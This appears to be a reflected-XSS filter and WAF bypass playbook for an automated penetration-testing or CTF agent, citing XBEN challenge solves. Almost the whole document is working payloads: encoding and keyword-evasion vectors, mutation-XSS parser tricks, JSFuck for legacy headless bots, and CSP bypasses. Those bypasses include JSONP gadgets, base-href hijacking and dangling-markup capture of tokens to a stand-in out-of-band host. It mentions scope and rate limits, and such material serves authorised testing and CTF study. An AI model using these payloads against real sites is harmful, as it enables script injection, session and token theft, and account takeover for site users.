# Filter / WAF bypass ladder for reflected XSS (step 6)
# Escalate only when the prior rung is blocked (mirror of the fetch ladder philosophy).
# Record every attempt in payloads_tried.jsonl: {payload, encoding, blocked, reflected, executed}.
# Stay in scope + rate-limited (roe-gate.md). The PoC must be the payload that ACTUALLY executed.

## Rung 0 — plain
`<svg onload=alert(1)>`

## Rung 1 — case / whitespace
```
<SvG OnLoAd=alert(1)>
<svg/onload=alert(1)>
<svg%09onload=alert(1)>      # tab
<svg%0aonload=alert(1)>      # newline
```

## Rung 2 — HTML entities / numeric refs (attribute & handler)
```
&#x6a;avascript:alert(1)           # javascript: in href
<img src=x onerror=&#97;lert(1)>
<svg onload=alert&#40;1&#41;>
```

## Rung 3 — URL / double / mixed encoding (reflected via query)
```
%3Csvg%20onload%3Dalert(1)%3E
%253Csvg...%253E                   # double-encode if one layer is stripped
```

## Rung 4 — no-parentheses / no-space / alt sinks (char or keyword filters)
```
<svg onload=alert`1`>              # backtick call
<img src=x onerror=alert`1`>
<svg><script>alert&#40;1&#41</script>
<svg onload=top[/al/.source+/ert/.source](1)>   # keyword split
```

## Rung 5 — tag/attr variety (blocklist gaps)
```
<body onresize=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<x contenteditable onbeforeinput=alert(1)>
<img src=x onerror=alert('XSS')>     # when ONLY `script` is stripped + reflection is raw -> event-handler tag, no <script> needed
```
**Single-keyword SUBSTRING-strip (e.g. only `script` removed, raw reflection otherwise).** First choice: sidestep
with an event-handler tag (`<img onerror>`/`<svg onload>`) — no `<script>` required. If a script tag IS needed
and the strip is a SINGLE non-recursive pass, nest-double the keyword so one removal reassembles it:
`<scrscriptipt>`→`<script>`, `onfoonfocuscus`→`onfocus`. (XBEN-062: `script` stripped, raw reflection in a
`value="…"` attr → `"><img src=x onerror=alert('XSS')>`.)

**WHOLE-TAG stripper (`<[^>]*>` — removes any complete `<…>` that HAS a closing `>`).** You can't keep a
self-contained tag, so inject an **UNCLOSED** tag (omit the `>`) and let the PAGE'S OWN following markup supply the
`>` that closes it in the browser. Use `/` as the attribute separator if whitespace is also stripped:
`<svg/onload=alert('XSS')` (no trailing `>`) — the template's own trailing `</form>`/`</div>` closes the tag.
(XBEN-011: whitespace-strip + `<[^>]*>` tag-strip → `<svg/onload=alert('XSS')` fired.) This is distinct from the
tag-name off-by-one sweep.

**Legacy-PhantomJS Dalgona bot vector reliability (server-side judge):** prefer `<svg/onload>` and
`autofocus`+`onfocus` (the bot dispatches focus) — `img onerror` and `details ontoggle` are UNRELIABLE on these
bots (the error/toggle path often doesn't fire). If a handler "doesn't fire" (TypeError oracle), swap the vector
before assuming the filter blocked it.

## Rung 6 — unicode / mutation / exotic
```
<svg onload=alert(1)>
<noscript><p title="</noscript><svg onload=alert(1)>">   # mXSS
```

## Notes
- Identify WHICH character/keyword is filtered (break it down), then pick the lowest rung that bypasses it — don't jump to rung 6.
- A payload that is *reflected but encoded* is NOT a bypass. Confirm execution (verify.md).
- If a CSP blocks inline handlers, look for an allowed-source gadget or report as "reflected, non-executing under CSP" (low/info).

---

## Extended arsenal — encoding & character-set evasion
### HTML entity encoding (attribute / handler / scheme contexts)
Entities decode in HTML attribute & text contexts but NOT inside a raw `<script>` block. `javascript:`
is matched AFTER entity-decode, so entity-encoding any scheme char defeats keyword filters.
```
&#106;avascript:alert(1)            # decimal
&#0000106;avascript:alert(1)        # zero-padded decimal
&#x6a;avascript:alert(1)            # hex
&#X6A;avascript:alert(1)            # uppercase X
&#106avascript:alert(1)             # missing ; (decodes before a non-digit)
java&Tab;script:alert(1)            # named ref TAB
java&NewLine;script:alert(1)        # named ref newline
javascript&colon;alert(1)           # &colon; for :
alert&lpar;1&rpar;                  # &lpar;/&rpar; for ( )
<img src=x onerror=&#97;lert(1)>    # entity in a handler value
```
### JS numeric / unicode escapes (JS string or code context)
```
\x61lert(1)                         # \xHH
alert(1)                       # \uHHHH
\u{61}lert(1)                       # ES6 \u{...}
\141lert(1)                         # octal (legacy)
'\x3cimg src=x onerror=alert(1)\x3e'    # build markup inside a JS string sink
```
### URL encoding layers
```
%3Csvg%20onload%3Dalert(1)%3E       # single
%253Csvg%2520onload%253D...%253E    # double (one layer stripped upstream)
%u003Csvg...                        # %uXXXX (legacy IIS/.NET)
%c0%bc svg...                       # overlong UTF-8 '<' (legacy decoders)
```
### Whitespace & separator swaps (tag ↔ attr ↔ handler)
Valid separators: space `%20`, TAB `%09`, LF `%0a`, CR `%0d`, FF `%0c`, `/`, and (some engines) VT `%0b`.
```
<svg/onload=alert(1)>
<svg%09onload=alert(1)>
<svg%0conload=alert(1)>
<svg//onload=alert(1)>
<img/src=x/onerror=alert(1)>
<svg onload%20=alert(1)>            # space around the =
```

## Extended arsenal — call/keyword evasion (char & keyword blocklists)
### Build the string without the literal keyword
```
top['al'+'ert'](1)
top[/al/.source+/ert/.source](1)
window['\x61lert'](1)
self[atob('YWxlcnQ=')](1)
window[String.fromCharCode(97,108,101,114,116)](1)
eval(atob('YWxlcnQoMSk='))          # base64 alert(1)
Function('alert(1)')()
setTimeout('alert(1)')
```
### No-parentheses calls
```
<svg onload="window.onerror=eval;throw'=alert\x281\x29'">
<img src=x onerror="throw onerror=alert,1">
<img src=x onerror=alert%26%230000041;1)>    # entity ( inside a handler
location=name                                 # with window.name='javascript:alert(1)'
```
### No-space / slash-only
```
<svg/onload=alert(1)>
<img/src/onerror=alert(1)>
```

## Extended arsenal — mutation XSS (mXSS) parser-confusion
The sanitizer sees inert markup; the browser re-parses the serialized output into live markup. Prime
targets: output sanitized THEN re-inserted via `innerHTML`, and HTML↔SVG↔MathML foreign-content switches.
```
<svg></p><style><a id="</style><img src=x onerror=alert(1)>">
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
<svg><p><style><!--</style><img src=x onerror=alert(1)>
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<listing>&lt;img src=x onerror=alert(1)&gt;</listing>     # some rich renderers decode
<img src="x`<img src=x onerror=alert(1)>">               # backtick-attr mutation (legacy)
<table><caption><svg><style><img src=x onerror=alert(1)>  # foster-parenting
```
mXSS is browser/parser-version-specific — confirm EXECUTION in the real target build; a vector that
mutates in one engine can be inert in another.

## Extended arsenal — charset-restricted / alphanumeric-free (JSFuck)
When the filter strips **all letters + digits** (and often `<>`), route to a charset-constrained encoder that
builds the whole call from a tiny symbol set. JSFuck uses only `[]()!+`; numbers come from `+[]`/`+!+[]` sums,
strings from coercions (`(![]+[])`="false", `(!![]+[])`="true", `([][[]]+[])`="undefined", `([]+{})`=
"[object Object]"), and the call primitive from `[]["filter"]["constructor"](…)()`.
- **MATCH THE ENCODER TO THE TARGET JS ENGINE.** The public aemkei/jsfuck (v0.5.x) builds primitives from
  `Array.prototype.at` / `.entries()` (ES2022/ES6) — these **throw on legacy PhantomJS / old WebKit**, the exact
  bot XBEN "Dalgona" XSS challenges run. For a legacy bot, use an **ES5-only** encoder: `filter`+`constructor`
  (not `.at`), stable coercions above, and **octal string escapes** for hard chars (`"\130\123\123"` = `XSS`)
  so you never build capital letters. Validate the index math locally before sending.
- If real parens/quotes/backslash are ALLOWED syntax (filter bans only alphanumerics+`<>`), simplify: call the
  global via `Function("return alert")()` and get `"`/`\` from the literals `"\""`/`"\\"`; "XSS" via a nested
  `Function('return"\130\123\123"')()`. (XBEN-010 solve.)

## CTF / server-side-verifier-bot mode (solve via the app's OWN headless bot)
Some challenges GRADE the XSS with their own server-side headless browser that hooks `window.alert/confirm/
prompt`, reads the first message, and returns the flag inline when it equals a REQUIRED string (e.g. exactly
`XSS`, capitalized — not `alert(1)`). Then you need no browser of your own: POST the payload, grep the response.
- Use the bot's inline feedback as a free ORACLE: "you did an alert with `<X>` instead of ..." = fired but wrong
  message (fix the string); a parser/`TypeError` artifact = your JS didn't run (fix the breakout/encoder);
  "Congratulations … flag" = win. Target the EXACT required message.
- **Probe filter-CLEAN first.** A payload containing a banned char may render a *different* (error/HTML-body)
  context and hide the real sink — classify the context with an innocuous clean value before weaponizing.
- **First-char-after-`<` sweep (finds off-by-one tag-filter gaps in ~30 deterministic requests).** Tag-name
  blocklists are often a regex like `<[a-yA-Y/]+` — an OFF-BY-ONE (`[a-y]` where the author meant `[a-z]`).
  Enumerate the single char right after `<` (a-z, A-Z, 0-9, `_ ! ? / :` and space), reading blocked
  ("Sorry, you can't use that tag") vs reflected, to pin exactly what slips through (here: `<z`/`<Z`, `<`+digit,
  `<`+non-letter). Then build your element from the surviving prefix.
- **When the bot DISPATCHES focus** to `[autofocus]`/`[onfocus]` (rather than relying on real-browser autofocus),
  you are NOT limited to known focusable tags: ANY tag name that survives the filter — including an UNKNOWN /
  CUSTOM element with no tabindex — plus `onfocus` executes. That turns a lone allowed `<z` prefix into an
  instant win: `<z autofocus onfocus=alert('XSS')>` (XBEN-018). The "didn't fire" baseline from this bot is its
  own alert-hook `TypeError: … unconfigurable property`, not a clean "no alert" — read it as non-execution.

## Extended arsenal — CSP bypass patterns
Read the policy first: `script-src`, `object-src`, `base-uri`, `default-src`, and whether
`unsafe-inline`/`unsafe-eval`/`strict-dynamic`/nonces/hashes are present.
### Weak-policy gaps
```
# 'unsafe-inline' present → any inline handler/script runs (policy is cosmetic)
# missing object-src → <object data=//HOST/x> / data: plugin payloads (legacy)
# missing base-uri + a later relative <script src=rel.js> → <base href=//HOST/> hijacks it
# wildcard/host-by-path or http: scheme-source → host your script on an allowed origin
```
### Allowlisted-origin gadgets
```
# JSONP on an allowlisted host → arbitrary call:
<script src="//ALLOWED.cdn/api/jsonp?callback=alert(1)//"></script>
# open redirect on an allowlisted host → bounce to your JS (when src allows that host by path)
# framework "script gadget" files on an allowlisted CDN that turn benign markup into execution
#   under 'unsafe-eval' (template loaders, data-binding bootstrappers)
```
### Nonce / hash flaws
```
<script nonce=REFLECTED_NONCE>alert(1)</script>     # nonce echoed in the response & reusable
# predictable/static nonce across responses → reuse it
# 'strict-dynamic' + an injectable trusted script that createElement('script') from your input
```
### base-uri / dangling-markup capture (no script needed)
```
<base href=//TOKEN.oob.example/>    # base-uri unset → relative resource loads go to OOB
<img src='//TOKEN.oob.example/c?    # unterminated attr swallows markup (incl. a nonce/token) to OOB
```
Dangling markup is data-exfil / token-capture, not code exec — rate it accordingly; keep the sink a
benign `TOKEN.oob.example`.
### Downgrade honesty
Tight allowlist + no inline + no eval + no gadget ⇒ record "reflected, non-executing under CSP"
(info/low). Reflection is not a bypass (verify.md).
